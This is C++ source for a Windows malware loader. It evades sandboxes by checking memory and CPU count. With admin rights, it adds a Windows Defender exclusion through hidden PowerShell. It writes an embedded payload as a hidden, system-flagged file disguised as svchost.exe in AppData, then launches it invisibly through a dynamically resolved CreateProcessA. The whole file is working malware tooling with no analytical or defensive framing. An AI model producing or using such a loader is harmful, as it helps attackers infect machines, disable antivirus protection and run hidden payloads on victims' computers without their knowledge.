// language: C++, file: loader.cpp, target: Windows x64
#include <windows.h>
#include <stdint.h>
#include <string.h>
#include "payload.hpp"

bool is_sandbox() {
    MEMORYSTATUSEX memInfo; memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    if (memInfo.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return true;
    SYSTEM_INFO sysInfo; GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2) return true;
    return false;
}

// BUGFIX: was system("net session") which flashed cmd window
// now uses TokenElevation — no process spawn, no window flash
bool is_admin() {
    HANDLE hToken;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) return false;
    TOKEN_ELEVATION elev;
    DWORD retLen;
    BOOL ok = GetTokenInformation(hToken, TokenElevation, &elev, sizeof(elev), &retLen);
    CloseHandle(hToken);
    return ok && elev.TokenIsElevated != 0;
}

void add_defender_exclusion(const char* path) {
    if (!is_admin()) return;
    char cmd[1024];
    wsprintfA(cmd,
        "powershell -WindowStyle Hidden -NoProfile -Command "
        "\"Add-MpPreference -ExclusionPath '%s' -ErrorAction SilentlyContinue\"",
        path);
    WinExec(cmd, SW_HIDE);
    Sleep(500);
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    if (is_sandbox()) return 0;

    char base[MAX_PATH];
    GetEnvironmentVariableA("APPDATA", base, MAX_PATH);

    char full_path[MAX_PATH];
    wsprintfA(full_path, "%s\\Microsoft\\Windows\\Templates\\svchost.exe", base);

    add_defender_exclusion(full_path);

    char dir_path[MAX_PATH];
    strcpy(dir_path, full_path);
    char* last_slash = strrchr(dir_path, '\\');
    if (last_slash) {
        *last_slash = '\0';
        CreateDirectoryA(dir_path, NULL);
    }

    HANDLE hFile = CreateFileA(full_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS,
                               FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
                               NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    WriteFile(hFile, payload, payload_len, &written, NULL);
    CloseHandle(hFile);

    HMODULE hK32 = GetModuleHandleA("kernel32.dll");
    FARPROC pCreateProcessA = GetProcAddress(hK32, "CreateProcessA");
    if (!pCreateProcessA) return 0;

    typedef BOOL (WINAPI* tCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
        LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR,
        LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    tCreateProcessA CreateProc = (tCreateProcessA)pCreateProcessA;

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    char cmd_line[MAX_PATH + 10];
    wsprintfA(cmd_line, "\"%s\"", full_path);

    CreateProc(NULL, cmd_line, NULL, NULL, FALSE,
               0x01000000 | 0x08000000, NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread)  CloseHandle(pi.hThread);
    return 0;
}
